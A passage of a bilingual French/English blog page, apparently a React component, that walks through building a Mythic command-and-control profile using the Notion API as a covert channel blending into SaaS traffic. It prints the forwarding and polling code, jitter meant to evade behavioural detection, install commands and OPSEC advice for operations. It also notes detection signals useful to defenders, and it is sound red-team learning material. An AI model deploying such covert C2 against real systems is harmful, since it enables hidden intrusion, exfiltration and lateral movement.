        if "instances" in data and isinstance(data["instances"], list) and data["instances"]:
            data = data["instances"][0]
        return data

    # Fallback dev local : variables d'environnement
    return {
        "integration_token": os.environ.get("NOTION_TOKEN", ""),
        "database_id":       os.environ.get("NOTION_DB_ID", ""),
        "callback_interval": int(os.environ.get("CALLBACK_INTERVAL", "10")),
        "callback_jitter":   int(os.environ.get("CALLBACK_JITTER", "10")),
    }`}
          </CodeBlock>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Forward vers Mythic : forward_to_mythic()
          </>} en={<>Forwarding to Mythic: forward_to_mythic()</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Mythic expose un endpoint interne sur le réseau Docker :{" "}
            <code className="rounded bg-muted px-1">http://mythic_server:17443/agent_message</code>.
            Le profil C2 POST les données brutes de l&apos;agent à cet endpoint,
            avec un header{" "}
            <code className="rounded bg-muted px-1">mythic: notion</code> qui
            identifie le profil. Mythic décrypte, traite, et retourne la réponse
            chiffrée.
          </>} en={<>Mythic exposes an internal endpoint on the Docker network:{" "} <code className="rounded bg-muted px-1">http://mythic_server:17443/agent_message</code>. The C2 profile POSTs the agent&apos;s raw data to it, with a{" "} <code className="rounded bg-muted px-1">mythic: notion</code> header that identifies the profile. Mythic decrypts, processes, and returns the encrypted response.</>} /></p>
          <CodeBlock title="main.py : forward_to_mythic()">
{`MYTHIC_AGENT_URL = f"http://{MYTHIC_SERVER_HOST}:{MYTHIC_SERVER_PORT}/agent_message"

async def forward_to_mythic(data: bytes) -> bytes:
    async with httpx.AsyncClient() as client:
        resp = await client.post(
            MYTHIC_AGENT_URL,
            content=data,
            headers={
                "Content-Type": "application/octet-stream",
                "mythic": "notion",
            },
            timeout=30.0,
        )
        resp.raise_for_status()
        return resp.content`}
          </CodeBlock>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            La boucle principale : poll_loop()
          </>} en={<>The main loop: poll_loop()</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            À chaque itération : query les pages{" "}
            <code className="rounded bg-muted px-1">direction=in</code> non
            traitées, pour chacune lire le payload, le forwarder à Mythic, poster
            la réponse en{" "}
            <code className="rounded bg-muted px-1">direction=out</code>, marquer
            la page originale comme traitée. Ensuite, un second pass pour
            archiver les pages{" "}
            <code className="rounded bg-muted px-1">direction=out</code> déjà
            marquées <code className="rounded bg-muted px-1">processed</code>{" "}
            par l&apos;agent. Puis on attend.
          </>} en={<>On each iteration: query unprocessed{" "} <code className="rounded bg-muted px-1">direction=in</code> pages, and for each one read the payload, forward it to Mythic, post the response as{" "} <code className="rounded bg-muted px-1">direction=out</code>, and mark the original page as processed. Then a second pass archives the{" "} <code className="rounded bg-muted px-1">direction=out</code> pages the agent has already marked <code className="rounded bg-muted px-1">processed</code>. Then we wait.</>} /></p>
          <CodeBlock title={<T fr="main.py : poll_loop() (simplifié)" en="main.py: poll_loop() (simplified)" />}>
{`async def poll_loop(notion: NotionClient, interval: int, jitter: int) -> None:
    while True:
        # 1. Traiter les messages entrants
        pages = await notion.query_pending(direction="in")
        for page in pages:
            page_id  = page["id"]
            agent_id = NotionClient.get_agent_id(page)

            data     = await notion.read_message_data(page_id)
            response = await forward_to_mythic(data)

            await notion.create_response_page(agent_id, response, direction="out")
            await notion.mark_processed(page_id)

        # 2. Nettoyer les pages "out" déjà consommées par l'agent
        stale = await notion.query_processed_out()
        for page in stale:
            await notion.archive_page(page["id"])

        # 3. Attendre avec jitter
        await asyncio.sleep(compute_sleep(interval, jitter))`}
          </CodeBlock>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold">
            Jitter
          </h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le jitter est un pourcentage appliqué à l&apos;intervalle. Si
            l&apos;intervalle est 10s et le jitter 20%, le sleep sera entre 8 et
            12 secondes, tiré aléatoirement à chaque itération. C&apos;est une
            mesure de base contre la détection comportementale qui cherche des
            patterns de timing réguliers.
          </>} en={<>Jitter is a percentage applied to the interval. If the interval is 10s and the jitter 20%, the sleep is somewhere between 8 and 12 seconds, picked at random on each iteration. It&apos;s a basic measure against behavioural detection looking for regular timing patterns.</>} /></p>
          <CodeBlock title="main.py : compute_sleep()">
{`def compute_sleep(interval: int, jitter: int) -> float:
    if jitter <= 0:
        return float(interval)
    delta = interval * (jitter / 100.0)
    return max(1.0, interval + random.uniform(-delta, delta))`}
          </CodeBlock>
        </section>

        {/* 6. Notion.py */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Package className="size-5 text-primary" />
            6. Notion.py : La classe C2Profile
          </>} en={<><Package className="size-5 text-primary" /> 6. Notion.py: the C2Profile class</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            C&apos;est le point d&apos;entrée que Mythic charge via{" "}
            <code className="rounded bg-muted px-1">mythic_container</code>. Il
            déclare le profil, ses métadonnées, ses paramètres, et démarre le
            service qui connecte le container à l&apos;orchestrateur Mythic.
          </>} en={<>This is the entry point Mythic loads through{" "} <code className="rounded bg-muted px-1">mythic_container</code>. It declares the profile, its metadata and its parameters, and starts the service that connects the container to the Mythic orchestrator.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            La classe hérite de{" "}
            <code className="rounded bg-muted px-1">C2Profile</code>. Quelques
            attributs importants :
          </>} en={<>The class inherits from{" "} <code className="rounded bg-muted px-1">C2Profile</code>. A few important attributes:</>} /></p>
          <ul className="list-disc list-inside space-y-2 text-sm text-muted-foreground mb-4">
            <li><T fr={<>
              <code className="rounded bg-muted px-1">is_p2p_c2 = False</code> :
              canal direct server-routed, pas peer-to-peer
            </>} en={<><code className="rounded bg-muted px-1">is_p2p_c2 = False</code>: direct server-routed channel, not peer-to-peer</>} /></li>
            <li><T fr={<>
              <code className="rounded bg-muted px-1">is_server_routed = True</code> :
              le serveur Mythic route les messages vers les agents
            </>} en={<><code className="rounded bg-muted px-1">is_server_routed = True</code>: the Mythic server routes messages to the agents</>} /></li>
            <li><T fr={<>
              <code className="rounded bg-muted px-1">mythic_encrypts = True</code> :
              Mythic gère le chiffrement, le profil ne voit que du base64 opaque
            </>} en={<><code className="rounded bg-muted px-1">mythic_encrypts = True</code>: Mythic handles encryption, the profile only ever sees opaque base64</>} /></li>
            <li><T fr={<>
              <code className="rounded bg-muted px-1">server_binary_path</code> :
              chemin vers le script Python que Mythic lancera au démarrage du
              container
            </>} en={<><code className="rounded bg-muted px-1">server_binary_path</code>: path to the Python script Mythic launches when the container starts</>} /></li>
          </ul>
          <CodeBlock title="mythic/c2_functions/Notion.py">
{`from mythic_container.C2ProfileBase import C2Profile, C2ProfileParameter, ParameterType
import mythic_container.mythic_service
import pathlib


class notion(C2Profile):
    name        = "notion"
    description = (
        "C2 channel using Notion as a covert transport. "
        "Leverages the Notion API to store tasks and results in a shared database, "
        "blending into legitimate SaaS traffic (Living off Trusted Sites)."
    )
    author           = "@bbuddha"
    is_p2p_c2        = False
    is_server_routed = True
    mythic_encrypts  = True

    server_folder_path = pathlib.Path(__file__).parent.parent.parent / "c2_code"
    server_binary_path = server_folder_path / "main.py"

    parameters = [
        C2ProfileParameter(
            name="integration_token",
            description="Notion Integration Token (ntn_...)",
            parameter_type=ParameterType.String,
            required=True,
        ),
        C2ProfileParameter(
            name="database_id",
            description={<T fr="ID de la base de données Notion (32 caractères dans l'URL)" en="ID of the Notion database (32 characters in the URL)" />},
            parameter_type=ParameterType.String,
            required=True,
        ),
        C2ProfileParameter(
            name="callback_interval",
            description={<T fr="Intervalle de polling en secondes" en="Polling interval in seconds" />},
            default_value="10",
            parameter_type=ParameterType.Number,
            required=False,
        ),
        C2ProfileParameter(
            name="callback_jitter",
            description={<T fr="Jitter en % appliqué à l'intervalle (0-50)" en="Jitter in % applied to the interval (0-50)" />},
            default_value="10",
            parameter_type=ParameterType.Number,
            required=False,
        ),
    ]


mythic_container.mythic_service.start_and_run_forever()`}
          </CodeBlock>
          <InfoBox><T fr={<>
            L&apos;appel à{" "}
            <code className="rounded bg-muted px-1">start_and_run_forever()</code>{" "}
            à la fin du fichier est essentiel : c&apos;est lui qui connecte le
            container à RabbitMQ et maintient la connexion avec Mythic. Sans ça,
            le container démarre, enregistre le profil, et sort immédiatement.
          </>} en={<>The call to{" "} <code className="rounded bg-muted px-1">start_and_run_forever()</code>{" "} at the end of the file is essential: it&apos;s what connects the container to RabbitMQ and keeps the connection to Mythic alive. Without it, the container starts, registers the profile, and exits straight away.</>} /></InfoBox>
        </section>

        {/* 7. Installation */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Terminal className="size-5 text-primary" />
            7. Installation dans Mythic
          </>} en={<><Terminal className="size-5 text-primary" /> 7. Installing it in Mythic</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Mythic fournit un outil CLI,{" "}
            <code className="rounded bg-muted px-1">mythic-cli</code>, pour
            installer des profils C2 et des agents. L&apos;installation
            télécharge le repo, construit l&apos;image Docker, et enregistre
            le profil dans Mythic.
          </>} en={<>Mythic ships a CLI tool,{" "} <code className="rounded bg-muted px-1">mythic-cli</code>, to install C2 profiles and agents. Installing downloads the repo, builds the Docker image, and registers the profile in Mythic.</>} /></p>
          <CodeBlock title={<T fr="Installation depuis GitHub" en="Installing from GitHub" />}>
{`cd /opt/Mythic
./mythic-cli install github https://github.com/0xbbuddha/notion-c2`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Ou depuis une copie locale :
          </>} en={<>Or from a local copy:</>} /></p>
          <CodeBlock title={<T fr="Installation depuis un dossier local" en="Installing from a local folder" />}>
{`./mythic-cli install folder /chemin/vers/notion-c2`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Une fois installé, le profil apparaît dans l&apos;UI Mythic sous{" "}
            <strong>C2 Profiles → notion</strong>. Il faut le démarrer et
            renseigner les deux paramètres obligatoires :
          </>} en={<>Once installed, the profile shows up in the Mythic UI under{" "} <strong>C2 Profiles → notion</strong>. You need to start it and fill in the two required parameters:</>} /></p>
          <ul className="list-disc list-inside space-y-1 text-sm text-muted-foreground mb-4">
            <li><T fr={<>
              <code className="rounded bg-muted px-1">integration_token</code> :
              le token Notion (<code className="rounded bg-muted px-1">ntn_...</code>)
            </>} en={<><code className="rounded bg-muted px-1">integration_token</code>: the Notion token (<code className="rounded bg-muted px-1">ntn_...</code>)</>} /></li>
            <li><T fr={<>
              <code className="rounded bg-muted px-1">database_id</code> : les
              32 caractères de l&apos;URL de la base
            </>} en={<><code className="rounded bg-muted px-1">database_id</code>: the 32 characters from the database URL</>} /></li>
          </ul>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le{" "}
            <code className="rounded bg-muted px-1">config.json</code> correspondant
            généré par Mythic ressemble à ça :
          </>} en={<>The matching{" "} <code className="rounded bg-muted px-1">config.json</code> generated by Mythic looks like this:</>} /></p>
          <CodeBlock title="config.json (exemple)">
{`{
  "integration_token": "ntn_XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX",
  "database_id": "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
  "callback_interval": 10,
  "callback_jitter": 10
}`}
          </CodeBlock>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Pour implémenter le côté agent (l&apos;implant), il faut que
            l&apos;agent implémente deux opérations contre l&apos;API Notion :
            créer des pages{" "}
            <code className="rounded bg-muted px-1">direction=in</code> pour
            envoyer des données, et requêter les pages{" "}
            <code className="rounded bg-muted px-1">direction=out</code>{" "}
            filtrées par son{" "}
            <code className="rounded bg-muted px-1">agent_id</code> pour
            recevoir les réponses. Le{" "}
            <code className="rounded bg-muted px-1">notion_client.py</code>{" "}
            fourni dans le repo sert de référence d&apos;implémentation.
          </>} en={<>To build the agent side (the implant), the agent has to implement two operations against the Notion API: create{" "} <code className="rounded bg-muted px-1">direction=in</code> pages to send data, and query{" "} <code className="rounded bg-muted px-1">direction=out</code>{" "} pages filtered by its{" "} <code className="rounded bg-muted px-1">agent_id</code> to receive responses. The{" "} <code className="rounded bg-muted px-1">notion_client.py</code>{" "} in the repo serves as a reference implementation.</>} /></p>
        </section>

        {/* 8. Limitations */}
        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Zap className="size-5 text-primary" />
            8. Limitations et considérations OPSEC
          </>} en={<><Zap className="size-5 text-primary" /> 8. Limitations and OPSEC considerations</>} /></h2>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Rate limit Notion
          </>} en={<>Notion rate limit</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            L&apos;API Notion est limitée à environ{" "}
            <strong>3 requêtes par seconde</strong>. Chaque message C2 génère
            plusieurs appels : création de page, lecture des blocs, PATCH pour
            archiver. Avec plusieurs agents actifs en même temps, les 429 se
            cumulent vite. Garder un{" "}
            <code className="rounded bg-muted px-1">callback_interval</code>{" "}
            d&apos;au moins 5s et ne pas descendre en dessous.
          </>} en={<>The Notion API is limited to about{" "} <strong>3 requests per second</strong>. Each C2 message triggers several calls: page creation, block reads, a PATCH to archive. With several agents active at once, the 429s stack up fast. Keep a{" "} <code className="rounded bg-muted px-1">callback_interval</code>{" "} of at least 5s and don&apos;t go below it.</>} /></p>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Latence
          </>} en={<>Latency</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le modèle de polling introduit une latence inhérente. Une commande
            exécutée sur l&apos;agent ne remonte pas avant le prochain cycle de
            polling. Avec un intervalle de 10s et du jitter, on est sur des
            boucles de 8 à 12 secondes minimum par aller-retour. Acceptable
            pour de l&apos;exfiltration ou du mouvement latéral discret, pas
            pour une session interactive.
          </>} en={<>The polling model brings built-in latency. A command run on the agent doesn&apos;t come back before the next polling cycle. With a 10s interval and jitter, you&apos;re looking at 8 to 12 second loops minimum per round trip. Fine for exfiltration or quiet lateral movement, not for an interactive session.</>} /></p>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            OPSEC : token et base de données
          </>} en={<>OPSEC: token and database</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le token d&apos;intégration Notion est la clé de toute
            l&apos;infrastructure. Si il est compromis, l&apos;adversaire peut
            lire tous les messages en transit. Quelques pratiques à garder en
            tête :
          </>} en={<>The Notion integration token is the key to the whole infrastructure. If it leaks, the adversary can read every message in transit. A few habits to keep in mind:</>} /></p>
          <ul className="list-disc list-inside space-y-2 text-sm text-muted-foreground mb-4">
            <li><T fr={<>
              Créer un workspace Notion dédié, pas l&apos;espace personnel
            </>} en={<>Create a dedicated Notion workspace, not your personal one</>} /></li>
            <li><T fr={<>
              Révoquer le token à la fin de l&apos;opération
            </>} en={<>Revoke the token at the end of the operation</>} /></li>
            <li><T fr={<>
              La base de données s&apos;auto-nettoie (pages archivées) mais une
              rotation de base peut être utile sur des opérations longues
            </>} en={<>The database cleans itself up (archived pages), but rotating the database can be useful on long operations</>} /></li>
            <li><T fr={<>
              <code className="rounded bg-muted px-1">mythic_encrypts = True</code> :
              Mythic chiffre le payload avant qu&apos;il arrive dans le profil.
              Même si quelqu&apos;un lit les pages Notion, il ne voit que du
              base64 opaque
            </>} en={<><code className="rounded bg-muted px-1">mythic_encrypts = True</code>: Mythic encrypts the payload before it reaches the profile. Even if someone reads the Notion pages, all they see is opaque base64</>} /></li>
          </ul>
          <h3 className="mt-6 mb-3 font-mono text-lg font-semibold"><T fr={<>
            Détection
          </>} en={<>Detection</>} /></h3>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le trafic vers{" "}
            <code className="rounded bg-muted px-1">api.notion.com</code> est
            TLS et se noie dans le trafic SaaS légitime. La détection devra
            passer par d&apos;autres signaux : comportement de l&apos;implant,
            volumes inhabituels de requêtes vers Notion, User-Agent anormal,
            ou corrélation des timestamps des pages avec des activités suspectes.
            C&apos;est justement l&apos;intérêt du LoTS : le vecteur réseau
            devient le bruit de fond.
          </>} en={<>Traffic to{" "} <code className="rounded bg-muted px-1">api.notion.com</code> is TLS and blends into legitimate SaaS traffic. Detection has to rely on other signals: implant behaviour, unusual request volumes to Notion, an odd User-Agent, or correlating page timestamps with suspicious activity. That&apos;s exactly the point of LoTS: the network vector becomes background noise.</>} /></p>
          <InfoBox><T fr={<>
            <strong>Pour aller plus loin</strong> : un vrai déploiement
            production mériterait d&apos;ajouter une couche de traduction
            (Mythic Translation Container) pour un chiffrement custom, et de
            gérer le multi-agent proprement avec une queue de messages par
            agent_id plutôt qu&apos;un poll global. L&apos;implémentation
            actuelle est fonctionnelle pour du lab et de l&apos;apprentissage.
          </>} en={<><strong>Going further</strong>: a real production deployment would deserve a translation layer (Mythic Translation Container) for custom encryption, and proper multi-agent handling with a message queue per agent_id rather than one global poll. The current implementation works for labs and learning.</>} /></InfoBox>
        </section>

        {/* Conclusion */}
        <section className="rounded-lg border border-primary/20 bg-primary/5 p-6">
          <h2 className="mb-4 font-mono text-xl font-semibold"><T fr={<>
            Ce que j&apos;en retire
          </>} en={<>What I take away from it</>} /></h2>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Le projet m&apos;a surtout appris comment Mythic est architecturé
            en interne. La séparation des responsabilités est vraiment propre :
            le framework ne fait aucune hypothèse sur le transport, et créer un
            nouveau canal revient à écrire un proxy Python asyncio avec une
            classe de configuration. C&apos;est élégant.
          </>} en={<>Above all, the project taught me how Mythic is built internally. The separation of concerns is really clean: the framework makes no assumption about transport, and adding a new channel comes down to writing an asyncio Python proxy with a config class. It&apos;s elegant.</>} /></p>
          <p className="text-muted-foreground mb-3"><T fr={<>
            Sur le fond LoTS, ce qui est intéressant ce n&apos;est pas Notion en
            particulier. N&apos;importe quel SaaS avec une API REST peut faire
            le job. C&apos;est le pattern : utiliser l&apos;infrastructure de
            l&apos;adversaire, ou plutôt l&apos;infrastructure qu&apos;il fait
            confiance, contre lui. Chaque domaine whitelisté dans son firewall
            est un canal C2 potentiel.
          </>} en={<>On LoTS itself, the interesting part isn&apos;t Notion in particular. Any SaaS with a REST API can do the job. It&apos;s the pattern: turning the infrastructure the defender trusts against them. Every domain allowlisted in their firewall is a potential C2 channel.</>} /></p>
          <p className="text-muted-foreground"><T fr={<>
            Le code est disponible sur{" "}
            <a
              href="https://github.com/0xbbuddha/notion"
              target="_blank"
              rel="noopener noreferrer"
              className="text-primary underline underline-offset-4 hover:no-underline"
            >
              github.com/0xbbuddha/notion-c2
            </a>
            . Pour authorized security testing seulement.
          </>} en={<>The code is available at{" "} <a href="https://github.com/0xbbuddha/notion" target="_blank" rel="noopener noreferrer" className="text-primary underline underline-offset-4 hover:no-underline" > github.com/0xbbuddha/notion-c2 </a> . For authorized security testing only.</>} /></p>
        </section>
      </article>
    </div>
  );
}
